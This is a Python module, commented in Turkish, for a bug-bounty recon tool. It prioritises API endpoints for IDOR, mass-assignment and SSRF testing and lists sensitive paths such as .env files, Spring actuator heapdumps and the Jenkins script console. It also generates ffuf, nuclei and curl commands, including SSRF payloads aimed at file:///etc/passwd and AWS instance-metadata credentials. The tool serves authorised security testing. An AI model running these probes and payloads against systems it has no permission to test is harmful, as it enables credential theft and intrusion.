"""
modules/bounty_mode.py — Recon Copilot v3 Bounty Mode
=======================================================
--bounty-mode bayrağı ile aktif olur.

İçerir:
  1. Mobile-First API Prioritizer — mobil/API endpoint'leri öne al
  2. Tech-Stack Smart Fuzzer     — teknolojiye özel path listesi + ffuf komutu
  3. SSRF Parameter Detector     — SSRF-prone parametreler + hazır interactsh komutu
  4. Profit Dashboard            — impact + bounty probability sıralaması

⚠️  Yalnızca açık izin verilen bug bounty hedeflerinde kullan.
"""

import re
import logging
from typing import List, Dict, Tuple, Optional
from dataclasses import dataclass, field
from urllib.parse import urlparse

logger = logging.getLogger(__name__)


# ─── 1. MOBILE-FIRST API DISCOVERY ───────────────────────────────────────────

# Bu kelimeler URL'de geçiyorsa mobil API olabilir — genelde daha az korumalı
MOBILE_API_SIGNALS = [
    "mobile", "android", "ios", "iphone", "ipad", "app",
    "v1", "v2", "v3", "v4", "api-v1", "api-v2", "api-v3",
    "m.", "m-api", "mapi", "mob", "native",
    "graphql", "gql",
    "rest", "json",
    "dev-api", "test-api", "stage-api", "staging-api",
]

# Mobil API'larda sık bulunan BOLA/IDOR sinyalleri
BOLA_PARAM_SIGNALS = [
    "user_id", "userId", "account_id", "accountId",
    "order_id", "orderId", "invoice_id", "invoiceId",
    "profile_id", "profileId", "customer_id", "customerId",
    "id", "uid", "oid", "rid",
]

# Mass Assignment için tehlikeli JSON field'lar
MASS_ASSIGNMENT_FIELDS = [
    "role", "is_admin", "admin", "verified", "status",
    "plan", "subscription", "permissions", "groups",
    "balance", "credits", "tier",
]

@dataclass
class MobileAPIFinding:
    url: str
    reason: str                    # Neden mobil API sayıldı
    bola_params: List[str]         # IDOR açık parametre isimleri
    mass_assign_risk: bool         # Mass assignment riski var mı
    priority_score: float          # 0-100
    test_commands: List[str]       # Çalıştıracak komutlar
    bounty_estimate: str


class MobileAPIDiscovery:
    """
    Bulunan asset'lerden mobil/API endpoint'leri tespit eder
    ve BOLA/IDOR + Mass Assignment açısından önceliklendirir.
    """

    def analyze(self, assets: list) -> List[MobileAPIFinding]:
        findings = []
        for asset in assets:
            url  = asset.value.lower()
            path = urlparse(url).path

            # Mobil sinyal kontrolü
            mobile_signals_found = [s for s in MOBILE_API_SIGNALS if s in url]
            if not mobile_signals_found:
                continue

            # BOLA parametre kontrolü
            params = getattr(asset, 'parameters', [])
            bola_params = [p for p in params if p.lower() in BOLA_PARAM_SIGNALS]

            # Mass assignment riski
            has_mass_risk = bool(bola_params) and any(
                m in str(getattr(asset, 'likely_vulns', [])).lower()
                for m in ["post", "put", "patch"]
            )

            # Öncelik skoru
            score = len(mobile_signals_found) * 15
            score += len(bola_params) * 20
            score += 25 if "graphql" in url else 0
            score += 20 if getattr(asset, 'status_code', 0) == 200 else 0
            score += 15 if has_mass_risk else 0
            score = min(score, 100)

            if score < 20:
                continue

            # Test komutları üret
            cmds = self._generate_test_commands(asset, bola_params)

            bounty = (
                "$2,000–$10,000" if "graphql" in url or len(bola_params) >= 2
                else "$500–$3,000" if bola_params
                else "$200–$1,000"
            )

            findings.append(MobileAPIFinding(
                url=asset.value,
                reason=", ".join(mobile_signals_found[:3]),
                bola_params=bola_params,
                mass_assign_risk=has_mass_risk,
                priority_score=score,
                test_commands=cmds,
                bounty_estimate=bounty,
            ))

        return sorted(findings, key=lambda f: f.priority_score, reverse=True)

    def _generate_test_commands(self, asset, bola_params: List[str]) -> List[str]:
        """Burp/curl ile kullanılabilecek test komutları üret."""
        url = asset.value
        cmds = []

        if "graphql" in url.lower():
            cmds.append(
                f'# GraphQL introspection:\n'
                f'curl -s -X POST {url} \\\n'
                f'  -H "Content-Type: application/json" \\\n'
                f'  -d \'{{"query":"{{__schema{{types{{name}}}}}}"}}\'  | jq .'
            )
            cmds.append(
                f'# GraphQL IDOR test — başka kullanıcı ID dene:\n'
                f'curl -s -X POST {url} \\\n'
                f'  -H "Content-Type: application/json" \\\n'
                f'  -H "Authorization: Bearer YOUR_TOKEN" \\\n'
                f'  -d \'{{"query":"{{user(id:2){{email role password}}}}"}}\'  | jq .'
            )

        if bola_params:
            for param in bola_params[:2]:
                cmds.append(
                    f'# IDOR test — {param} değerini değiştir:\n'
                    f'# 1. Kendi {param}\'ini bul (örn: 1234)\n'
                    f'# 2. Başka bir {param} dene (örn: 1235, 1233)\n'
                    f'curl -s "{url}?{param}=DIGER_KULLANICI_ID" \\\n'
                    f'  -H "Authorization: Bearer YOUR_TOKEN" | jq .'
                )

        cmds.append(
            f'# Mass Assignment testi — admin field ekle:\n'
            f'curl -s -X PUT {url} \\\n'
            f'  -H "Content-Type: application/json" \\\n'
            f'  -H "Authorization: Bearer YOUR_TOKEN" \\\n'
            f'  -d \'{{"role":"admin","is_admin":true,"plan":"enterprise"}}\' | jq .'
        )

        return cmds[:3]


# ─── 2. TECH-STACK SMART FUZZER ───────────────────────────────────────────────

# Her teknoloji için özel yol listesi
TECH_WORDLISTS: Dict[str, List[Tuple[str, str, str]]] = {
    # (path, açıklama, risk_seviyesi)
    "Spring Boot": [
        ("/actuator",              "Actuator endpoint listesi",           "critical"),
        ("/actuator/env",          "Environment variables + şifreler",    "critical"),
        ("/actuator/heapdump",     "JVM heap dump — bellekte şifre arama","critical"),
        ("/actuator/mappings",     "Tüm Spring route'ları",               "high"),
        ("/actuator/beans",        "Spring bean bağımlılıkları",          "high"),
        ("/actuator/httptrace",    "Son HTTP isteklerinin kaydı",         "high"),
        ("/actuator/loggers",      "Log seviyesi değiştirme",             "medium"),
        ("/v2/api-docs",           "Swagger v2 API dokümantasyonu",       "medium"),
        ("/v3/api-docs",           "OpenAPI v3 dokümantasyonu",           "medium"),
    ],
    "Laravel": [
        ("/.env",                  "Laravel env dosyası — DB şifresi",   "critical"),
        ("/storage/logs/laravel.log","Laravel uygulama logu",            "high"),
        ("/_ignition/execute-solution","Laravel debug RCE (CVE-2021-3129)","critical"),
        ("/telescope",             "Laravel Telescope debug paneli",     "high"),
        ("/horizon",               "Laravel Horizon kuyruk yönetimi",    "high"),
        ("/api/documentation",     "Laravel API dokümantasyonu",         "medium"),
    ],
    "Django": [
        ("/admin/",                "Django admin paneli",                "critical"),
        ("/static/admin/",         "Django admin static dosyaları",      "low"),
        ("/__debug__/",            "Django Debug Toolbar",               "high"),
        ("/api/schema/",           "DRF API schema",                     "medium"),
        ("/api/docs/",             "DRF Swagger UI",                     "medium"),
        ("/.env",                  "Django secret key ve DB ayarları",   "critical"),
    ],
    "WordPress": [
        ("/wp-json/wp/v2/users",   "Kullanıcı listesi — user enumeration","high"),
        ("/wp-json/wp/v2/posts",   "Post listesi",                       "low"),
        ("/wp-login.php",          "WP login — brute force / SQLi",      "high"),
        ("/xmlrpc.php",            "XML-RPC — brute force amplification","high"),
        ("/wp-config.php.bak",     "WP config backup — DB şifresi",      "critical"),
        ("/.git/config",           "Git repo açık",                      "critical"),
        ("/wp-content/debug.log",  "WordPress debug log",                "medium"),
    ],
    "Rails": [
        ("/rails/info/properties", "Rails ortam bilgisi (sadece dev)",   "high"),
        ("/rails/mailers",         "Mailer preview (sadece dev)",        "medium"),
        ("/.env",                  "Rails env — secret key base",        "critical"),
        ("/cable",                 "ActionCable WebSocket endpoint",     "medium"),
    ],
    "Flask": [
        ("/.env",                  "Flask secret key",                   "critical"),
        ("/console",               "Werkzeug interactive console (dev)", "critical"),
        ("/admin",                 "Flask-Admin paneli",                 "high"),
    ],
    "Express.js": [
        ("/.env",                  "Node.js env değişkenleri",           "critical"),
        ("/graphql",               "GraphQL endpoint",                   "high"),
        ("/api/v1/docs",           "Swagger UI",                         "medium"),
        ("/.git/config",           "Git repository açık",                "critical"),
    ],
    "Jenkins": [
        ("/script",                "Groovy script console — RCE",        "critical"),
        ("/credentials/",          "Kayıtlı kimlik bilgileri",           "critical"),
        ("/systemInfo",            "Sistem bilgisi",                     "high"),
        ("/asynchPeople/",         "Kullanıcı listesi",                  "medium"),
        ("/view/all/builds",       "Tüm build geçmişi",                  "medium"),
    ],
    "PHP": [
        ("/phpinfo.php",           "PHP bilgisi — tam konfigürasyon",    "high"),
        ("/.env",                  "PHP env dosyası",                    "critical"),
        ("/config.php.bak",        "Config backup",                      "critical"),
        ("/adminer.php",           "Adminer DB yönetim aracı",           "critical"),
        ("/phpmyadmin/",           "phpMyAdmin",                         "critical"),
        ("/.git/config",           "Git repo açık",                      "critical"),
    ],
    "Apache": [
        ("/server-status",         "Apache server-status sayfası",       "medium"),
        ("/server-info",           "Apache server-info",                  "medium"),
        ("/.htaccess",             ".htaccess dosyası",                   "medium"),
        ("/.htpasswd",             "HTTP basic auth şifre dosyası",       "critical"),
    ],
    "Nginx": [
        ("/nginx_status",          "Nginx status sayfası",               "low"),
        ("/.env",                  "Env dosyası",                        "critical"),
        ("/.git/config",           "Git repo açık",                      "critical"),
    ],
    "IIS": [
        ("/trace.axd",             ".NET trace bilgisi",                 "high"),
        ("/elmah.axd",             "ELMAH hata logları",                 "high"),
        ("/web.config.bak",        "Web config backup",                  "critical"),
        ("/_vti_bin/",             "SharePoint/FrontPage arayüzü",       "medium"),
    ],
    "GraphQL": [
        ("/graphql",               "GraphQL endpoint — introspection",   "high"),
        ("/graphiql",              "GraphiQL IDE — açık ise kritik",     "critical"),
        ("/api/graphql",           "API GraphQL endpoint",               "high"),
        ("/graphql/console",       "GraphQL console",                    "critical"),
    ],
    "Elasticsearch": [
        ("/_cat/indices",          "Index listesi — tüm veriler",        "critical"),
        ("/_cluster/health",       "Cluster durumu",                     "medium"),
        ("/_nodes",                "Node bilgisi",                       "medium"),
        ("/_search",               "Genel arama — tüm doc'lar",          "critical"),
    ],
    "Kubernetes": [
        ("/api/v1",                "K8s API",                            "critical"),
        ("/api/v1/namespaces",     "Namespace listesi",                  "critical"),
        ("/metrics",               "Prometheus metrics",                  "medium"),
        ("/healthz",               "Health check",                       "low"),
    ],
}

# Genel (her zaman test edilecek)
UNIVERSAL_PATHS = [
    ("/.env",                "Environment dosyası",        "critical"),
    ("/.git/config",         "Git repository",             "critical"),
    ("/.git/HEAD",           "Git HEAD",                   "critical"),
    ("/swagger.json",        "Swagger API spec",           "medium"),
    ("/openapi.json",        "OpenAPI spec",               "medium"),
    ("/api/v1",              "API v1 root",                "medium"),
    ("/api/v2",              "API v2 root",                "medium"),
    ("/robots.txt",          "Robots.txt — gizli yollar",  "low"),
    ("/sitemap.xml",         "Sitemap — gizli sayfalar",   "low"),
    ("/.well-known/security.txt", "Security policy",       "low"),
    ("/backup.zip",          "Backup arşivi",              "critical"),
    ("/backup.tar.gz",       "Backup arşivi",              "critical"),
    ("/dump.sql",            "SQL dump",                   "critical"),
    ("/phpinfo.php",         "PHP bilgisi",                "high"),
]


@dataclass
class TechFuzzResult:
    """Teknolojiye özel fuzzing sonucu."""
    domain: str
    tech_stack: List[str]
    paths_to_test: List[Tuple[str, str, str]]    # (path, desc, risk)
    ffuf_command: str
    curl_commands: List[str]
    nuclei_command: str
    total_paths: int


class TechStackFuzzer:
    """
    Tespit edilen teknolojiye göre özel path listesi üretir
    ve ffuf/curl/nuclei komutlarını hazırlar.
    Komutları ÜRETIR — çalıştırmaz (sen çalıştırırsın).
    """

    def generate(self, domain: str, tech_stack: List[str]) -> Optional[TechFuzzResult]:
        """Tech stack'e göre fuzzing planı oluştur."""
        paths = list(UNIVERSAL_PATHS)  # Her zaman test et
        matched_techs = []

        for tech in tech_stack:
            for tech_key, tech_paths in TECH_WORDLISTS.items():
                if tech_key.lower() in tech.lower() or tech.lower() in tech_key.lower():
                    paths.extend(tech_paths)
                    matched_techs.append(tech_key)
                    break

        if not paths:
            return None

        # Deduplicate
        seen = set()
        unique_paths = []
        for path_tuple in paths:
            if path_tuple[0] not in seen:
                seen.add(path_tuple[0])
                unique_paths.append(path_tuple)

        # Risk'e göre sırala
        risk_order = {"critical": 0, "high": 1, "medium": 2, "low": 3}
        unique_paths.sort(key=lambda x: risk_order.get(x[2], 4))

        # Geçici wordlist dosyası için path listesi
        path_list = "\n".join(p[0] for p in unique_paths)

        # ffuf komutu
        ffuf_cmd = (
            f"# Wordlist'i kaydet:\n"
            f"cat > /tmp/smart_wordlist.txt << 'EOF'\n{path_list}\nEOF\n\n"
            f"# ffuf ile çalıştır:\n"
            f"ffuf -w /tmp/smart_wordlist.txt -u https://{domain}FUZZ \\\n"
            f"  -mc 200,201,301,302,401,403 \\\n"
            f"  -fc 404 \\\n"
            f"  -t 20 \\\n"
            f"  -rate 30 \\\n"
            f"  -o /tmp/fuzz_{domain}.json \\\n"
            f"  -of json"
        )

        # Kritik path'ler için curl komutları
        critical_paths = [p for p in unique_paths if p[2] == "critical"]
        curl_cmds = [
            f"# {p[1]} ({p[2].upper()}):\ncurl -sk https://{domain}{p[0]} | head -100"
            for p in critical_paths[:5]
        ]

        # Nuclei komutu (teknolojiye özel template'ler)
        nuclei_tags = set()
        for tech in matched_techs:
            tag_map = {
                "Spring Boot": "spring",
                "Laravel":     "laravel",
                "WordPress":   "wordpress",
                "Jenkins":     "jenkins",
                "GraphQL":     "graphql",
                "PHP":         "php",
                "Django":      "django",
            }
            if tech in tag_map:
                nuclei_tags.add(tag_map[tech])
        nuclei_tags.update(["exposure", "misconfig", "config"])

        nuclei_cmd = (
            f"nuclei -u https://{domain} \\\n"
            f"  -tags {','.join(sorted(nuclei_tags))} \\\n"
            f"  -severity critical,high,medium \\\n"
            f"  -rate-limit 20 \\\n"
            f"  -timeout 5 \\\n"
            f"  -o /tmp/nuclei_{domain}.txt"
        )

        return TechFuzzResult(
            domain=domain,
            tech_stack=matched_techs or tech_stack,
            paths_to_test=unique_paths[:40],
            ffuf_command=ffuf_cmd,
            curl_commands=curl_cmds,
            nuclei_command=nuclei_cmd,
            total_paths=len(unique_paths),
        )


# ─── 3. SSRF PARAMETER DETECTOR ──────────────────────────────────────────────

SSRF_PARAMS = {
    "url":         "Doğrudan URL yükleme — SSRF ana riski",
    "redirect":    "Yönlendirme URL'i — open redirect + SSRF",
    "callback":    "Callback URL — blind SSRF",
    "webhook":     "Webhook endpoint — blind SSRF",
    "src":         "Kaynak URL",
    "source":      "Kaynak belirtme",
    "dest":        "Hedef URL",
    "destination": "Hedef URL",
    "next":        "Sonraki sayfa — redirect chain",
    "return":      "Dönüş URL'i",
    "returnUrl":   "Return URL",
    "return_url":  "Return URL",
    "proxy":       "Proxy URL — yüksek SSRF riski",
    "fetch":       "Fetch URL",
    "load":        "Load URL",
    "host":        "Host header injection",
    "to":          "To adresi",
    "image":       "Image URL — SSRF via image fetch",
    "img":         "Image URL",
    "avatar":      "Avatar URL",
    "icon":        "Icon URL",
    "file":        "Dosya yolu — LFI + SSRF",
    "path":        "Dosya yolu",
    "uri":         "URI — SSRF",
    "endpoint":    "Endpoint URL",
    "site":        "Site URL",
    "domain":      "Domain",
    "target":      "Hedef URL",
    "ref":         "Referans URL",
    "referrer":    "Referrer URL",
}

@dataclass
class SSRFCandidate:
    """SSRF açığı olabilecek parametre ve URL kombinasyonu."""
    url: str
    parameter: str
    description: str
    severity: str
    interactsh_command: str    # Hazır interactsh testi
    curl_commands: List[str]   # Manuel test komutları
    aws_metadata_cmd: str      # AWS metadata testi
    note: str


class SSRFDetector:
    """
    SSRF-prone parametreleri tespit eder ve
    test için hazır komutlar üretir.
    
    ÖNEMLİ: Bu sınıf YALNIZCA komut üretir.
    Üretilen komutları YALNIZCA izin verilen hedeflerde çalıştır.
    """

    def analyze(self, assets: list) -> List[SSRFCandidate]:
        candidates = []
        seen = set()

        for asset in assets:
            params = getattr(asset, 'parameters', [])
            for param in params:
                param_lower = param.lower()
                if param_lower not in SSRF_PARAMS:
                    continue

                key = f"{asset.value}:{param}"
                if key in seen:
                    continue
                seen.add(key)

                desc = SSRF_PARAMS[param_lower]
                candidate = self._build_candidate(asset.value, param, desc)
                candidates.append(candidate)

        return sorted(candidates, key=lambda c: {"critical":0,"high":1,"medium":2}.get(c.severity,3))

    def _build_candidate(self, url: str, param: str, desc: str) -> SSRFCandidate:
        # Risk seviyesi
        if param.lower() in ("url", "proxy", "webhook", "callback", "fetch"):
            severity = "critical"
        elif param.lower() in ("redirect", "dest", "src", "source", "next", "return"):
            severity = "high"
        else:
            severity = "medium"

        # Interactsh komutu — gerçek OOB testi için
        interactsh_cmd = (
            f"# Adım 1: interactsh client başlat (ayrı terminal):\n"
            f"interactsh-client\n\n"
            f"# Adım 2: Verilen INTERACTSH_URL'i bu komuta ekle:\n"
            f"curl -sk '{url}?{param}=https://INTERACTSH_URL/ssrf-{param}' \\\n"
            f"  -H 'Authorization: Bearer YOUR_TOKEN'\n\n"
            f"# Adım 3: interactsh terminalinde callback gelip gelmediğini izle"
        )

        # Manuel test komutları
        curl_cmds = [
            f"# Localhost testi:\ncurl -sk '{url}?{param}=http://127.0.0.1:8080/admin'",
            f"# Internal service testi:\ncurl -sk '{url}?{param}=http://169.254.169.254/'",
            f"# file:// protokol testi:\ncurl -sk '{url}?{param}=file:///etc/passwd'",
        ]

        # AWS metadata
        aws_cmd = (
            f"# AWS IMDSv1 metadata testi (sadece AWS hedeflerde):\n"
            f"curl -sk '{url}?{param}=http://169.254.169.254/latest/meta-data/iam/security-credentials/' \\\n"
            f"  -H 'Authorization: Bearer YOUR_TOKEN' | jq .\n\n"
            f"# Eğer response gelirse → kritik bounty (AWS credential exposure)"
        )

        return SSRFCandidate(
            url=url,
            parameter=param,
            description=desc,
            severity=severity,
            interactsh_command=interactsh_cmd,
            curl_commands=curl_cmds,
            aws_metadata_cmd=aws_cmd,
            note=f"Bu parametreye SSRF payload gönder: ?{param}=http://HEDEF",
        )


# ─── 4. PROFIT DASHBOARD ──────────────────────────────────────────────────────

@dataclass
class ProfitEntry:
    """Tek bir hedefin kar potansiyeli."""
    url: str
    risk_level: str
    score: float
    likely_vulns: List[str]
    bounty_estimate: str
    bounty_min: int
    bounty_max: int
    impact_score: float        # Etki puanı (0-10)
    probability_score: float   # Bulunma olasılığı (0-10)
    profit_score: float        # impact × probability
    time_estimate: str         # Tahmini test süresi
    why_valuable: str          # Neden değerli


class ProfitDashboard:
    """
    Tüm asset'leri impact × probability × bounty formülü ile sıralar.
    """

    # Vuln → (impact, probability, min_bounty, max_bounty)
    VULN_DATA = {
        "RCE":                    (10.0, 3.0,  5000,  50000),
        "Account Takeover":       (9.5,  4.0,  2000,  20000),
        "Auth Bypass":            (8.5,  5.0,  1000,  15000),
        "Privilege Escalation":   (8.5,  4.5,  1000,  10000),
        "SQLi":                   (8.0,  4.0,  1000,  15000),
        "SSRF":                   (7.5,  5.0,  1000,  10000),
        "Source Code Disclosure": (7.0,  6.0,  500,   5000),
        "Credential Exposure":    (9.0,  6.5,  1000,  10000),
        "IDOR":                   (7.0,  7.0,  200,   5000),
        "Mass Assignment":        (7.5,  5.0,  500,   5000),
        "File Upload":            (8.0,  4.0,  500,   10000),
        "Path Traversal":         (7.0,  4.5,  500,   5000),
        "CORS Misconfiguration":  (6.0,  6.0,  200,   3000),
        "GraphQL Introspection":  (5.0,  8.0,  100,   3000),
        "Info Disclosure":        (4.0,  8.5,  50,    500),
        "Open Redirect":          (3.0,  7.0,  50,    300),
        "XSS":                    (5.0,  6.0,  100,   3000),
    }

    def generate(self, assets: list, mobile_findings: List[MobileAPIFinding] = None) -> List[ProfitEntry]:
        entries = []

        for asset in assets:
            vulns = getattr(asset, 'likely_vulns', [])
            if not vulns:
                continue

            # En iyi vuln'u bul
            best_impact = 0.0
            best_prob   = 0.0
            best_min    = 50
            best_max    = 200
            for vuln in vulns:
                data = self.VULN_DATA.get(vuln)
                if data:
                    imp, prob, mn, mx = data
                    if imp * prob > best_impact * best_prob:
                        best_impact = imp
                        best_prob   = prob
                        best_min    = mn
                        best_max    = mx

            if best_impact == 0:
                continue

            # HTTP 200 olunca probability artır
            if getattr(asset, 'status_code', 0) == 200:
                best_prob = min(best_prob * 1.3, 10.0)

            # JS'den extract edilen endpoint → daha az bilinen = daha yüksek prob
            if "js_extracted" in getattr(asset, 'tags', []):
                best_prob = min(best_prob * 1.2, 10.0)

            profit_score = round(best_impact * best_prob, 1)

            # Test süresi tahmini
            if profit_score >= 60:
                time_est = "15–30 dk (önce bunu yap)"
            elif profit_score >= 35:
                time_est = "30–60 dk"
            else:
                time_est = "1–2 saat"

            # Neden değerli açıklaması
            why = self._explain(asset, vulns, best_impact, best_prob)

            entry = ProfitEntry(
                url=asset.value,
                risk_level=asset.risk_level.value if hasattr(asset.risk_level,'value') else str(asset.risk_level),
                score=asset.score,
                likely_vulns=vulns[:4],
                bounty_estimate=f"${best_min:,}–${best_max:,}",
                bounty_min=best_min,
                bounty_max=best_max,
                impact_score=best_impact,
                probability_score=round(best_prob, 1),
                profit_score=profit_score,
                time_estimate=time_est,
                why_valuable=why,
            )
            entries.append(entry)

        return sorted(entries, key=lambda e: e.profit_score, reverse=True)

    def _explain(self, asset, vulns: List[str], impact: float, prob: float) -> str:
        parts = []
        url = asset.value.lower()

        if "graphql" in url:
            parts.append("GraphQL → introspection dene + IDOR")
        if "admin" in url:
            parts.append("Admin panel → auth bypass/default creds")
        if "upload" in url:
            parts.append("Upload → file type bypass + RCE")
        if getattr(asset, 'cors_misconfigured', False):
            parts.append("CORS açık → cross-origin data okuma")
        if any(t in str(getattr(asset,'tech_names',[])) for t in ["Spring", "Actuator"]):
            parts.append("Spring Boot → actuator/env dene")
        if "js_extracted" in getattr(asset, 'tags', []):
            parts.append("JS'den keşfedildi → gizli endpoint")

        if not parts:
            top_vuln = vulns[0] if vulns else "unknown"
            parts.append(f"{top_vuln} riski var")

        return " | ".join(parts[:3])

    def format_terminal(self, entries: List[ProfitEntry], colors, top_n: int = 10) -> str:
        C = colors
        if not entries:
            return f"  {C.DIM}Profit analizi için yeterli veri yok{C.RST}\n"

        lines = [f"\n  {C.BOLD}{'#':<3} {'PROFIT':>6}  {'BOUNTY':>14}  {'SÜRE':<18}  URL{C.RST}"]
        lines.append(f"  {C.DIM}{'─'*80}{C.RST}")

        for i, e in enumerate(entries[:top_n], 1):
            if e.profit_score >= 70:
                pc = C.RED + C.BOLD
                badge = "💰💰💰"
            elif e.profit_score >= 45:
                pc = C.ORG + C.BOLD
                badge = "💰💰"
            elif e.profit_score >= 25:
                pc = C.YLW
                badge = "💰"
            else:
                pc = C.DIM
                badge = "  "

            url_short = e.url if len(e.url) <= 55 else e.url[:52] + "..."
            lines.append(
                f"  {C.DIM}{i:>2}.{C.RST} {pc}{e.profit_score:>5.1f}{C.RST}  "
                f"{C.GRN}{e.bounty_estimate:>14}{C.RST}  "
                f"{C.DIM}{e.time_estimate:<18}{C.RST}  "
                f"{badge} {url_short}"
            )
            if e.why_valuable:
                lines.append(f"       {C.DIM}→ {e.why_valuable}{C.RST}")

        total_min = sum(e.bounty_min for e in entries[:top_n])
        total_max = sum(e.bounty_max for e in entries[:top_n])
        lines.append(f"\n  {C.DIM}{'─'*80}{C.RST}")
        lines.append(
            f"  {C.BOLD}Toplam potansiyel (top {top_n}):{C.RST} "
            f"{C.GRN}${total_min:,} – ${total_max:,}{C.RST}"
        )

        return '\n'.join(lines)

    def format_markdown(self, entries: List[ProfitEntry]) -> str:
        if not entries:
            return "## 💰 Profit Dashboard\n\nYeterli veri yok.\n"

        total_min = sum(e.bounty_min for e in entries)
        total_max = sum(e.bounty_max for e in entries)

        lines = [
            "## 💰 Profit Dashboard — Bounty Öncelik Sıralaması",
            "",
            f"> **Toplam potansiyel:** ${total_min:,} – ${total_max:,}",
            f"> **Analiz edilen hedef:** {len(entries)} adet",
            "",
            "| # | Profit | Bounty | Test Süresi | Açıklar | URL |",
            "|---|--------|--------|-------------|---------|-----|",
        ]

        for i, e in enumerate(entries, 1):
            icon = "🔴" if e.profit_score >= 70 else "🟠" if e.profit_score >= 45 else "🟡"
            vulns = ", ".join(e.likely_vulns[:2])
            lines.append(
                f"| {i} | {icon} {e.profit_score:.0f} | {e.bounty_estimate} "
                f"| {e.time_estimate} | {vulns} | `{e.url}` |"
            )

        lines += [
            "",
            "### Detaylı Analiz",
            "",
        ]

        for e in entries[:8]:
            lines += [
                f"#### `{e.url}`",
                f"- **Profit Skoru:** {e.profit_score:.1f} (Impact {e.impact_score:.0f} × Prob {e.probability_score:.1f})",
                f"- **Bounty Tahmini:** {e.bounty_estimate}",
                f"- **Test Süresi:** {e.time_estimate}",
                f"- **Muhtemel Açıklar:** {', '.join(e.likely_vulns)}",
                f"- **Neden Değerli:** {e.why_valuable}",
                "",
            ]

        return "\n".join(lines)
